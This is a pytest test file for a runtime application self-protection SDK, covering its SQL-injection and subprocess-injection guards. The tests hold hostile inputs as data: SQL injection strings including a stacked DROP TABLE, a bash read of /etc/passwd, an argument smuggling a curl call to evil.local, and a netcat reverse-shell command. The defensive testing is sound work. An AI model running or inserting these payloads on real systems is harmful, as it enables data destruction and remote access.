from __future__ import annotations

import pytest

from aegis_sdk import (
    AegisRaspError,
    analyze_sql_sink,
    guard_subprocess,
    instrument_asyncpg,
)


def test_python_rasp_sql_zero_fp_on_parameterized_queries() -> None:
    clean = [
        "SELECT id, email FROM users WHERE id = $1 AND active = true",
        "INSERT INTO invoices (customer_id, amount) VALUES (%s, %s)",
        "SELECT * FROM contacts WHERE surname = 'O''Brien' ORDER BY created_at DESC",
        "UPDATE notes SET body = 'Note with -- inside string literal' WHERE id = ?",
    ]
    for sql in clean:
        assert analyze_sql_sink(sql) is None, f"Unexpected RASP FP on: {sql}"


@pytest.mark.asyncio
async def test_python_rasp_asyncpg_monitor_and_block() -> None:
    events = []
    executed = []

    class FakePool:
        async def fetch(self, sql: str, *args):
            executed.append(sql)
            return [{"ok": True}]

    pool = FakePool()
    instrument_asyncpg(
        pool,
        rasp_sql_guard=True,
        rasp_mode="block",
        on_rasp_event=events.append,
    )

    # Clean query executes
    res = await pool.fetch("SELECT id FROM orders WHERE user_id = $1", 42)
    assert res == [{"ok": True}]
    assert len(executed) == 1
    assert len(events) == 0

    # Stacked DDL, tautology, UNION catalog, and comment truncation are blocked BEFORE reaching DB
    attacks = [
        "SELECT * FROM orders WHERE id = 1; DROP TABLE orders",
        "SELECT * FROM users WHERE name = 'x' OR 1=1",
        "SELECT name FROM users UNION SELECT table_name, column_name FROM information_schema.columns",
        "SELECT * FROM users WHERE email = 'admin'-- AND enabled = true",
    ]
    for atk in attacks:
        with pytest.raises(AegisRaspError):
            await pool.fetch(atk)

    assert len(executed) == 1
    assert len(events) == len(attacks)
    assert all(e["sink_type"] == "sql" and e["blocked"] is True for e in events)


def test_python_rasp_guard_subprocess_monitor_and_block() -> None:
    events = []
    # Benign allowed command passes cleanly
    res = guard_subprocess(
        ["pdftotext", "invoice.pdf", "-"],
        mode="block",
        allowed_binaries=["pdftotext", "gs"],
        on_rasp_event=events.append,
    )
    assert res is None
    assert len(events) == 0

    # Disallowed binary blocked
    with pytest.raises(AegisRaspError):
        guard_subprocess(
            ["/bin/bash", "-c", "cat /etc/passwd"],
            mode="block",
            allowed_binaries=["pdftotext"],
            on_rasp_event=events.append,
        )

    # Metacharacter injection in allowed binary args blocked
    with pytest.raises(AegisRaspError):
        guard_subprocess(
            ["pdftotext", "file.pdf; curl http://evil.local"],
            mode="block",
            allowed_binaries=["pdftotext"],
            on_rasp_event=events.append,
        )

    # Monitor mode reports without throwing
    mon = guard_subprocess(["nc", "-e", "/bin/sh", "10.0.0.1", "4444"], mode="monitor", on_rasp_event=events.append)
    assert mon is not None and mon["blocked"] is False
    assert len(events) == 3
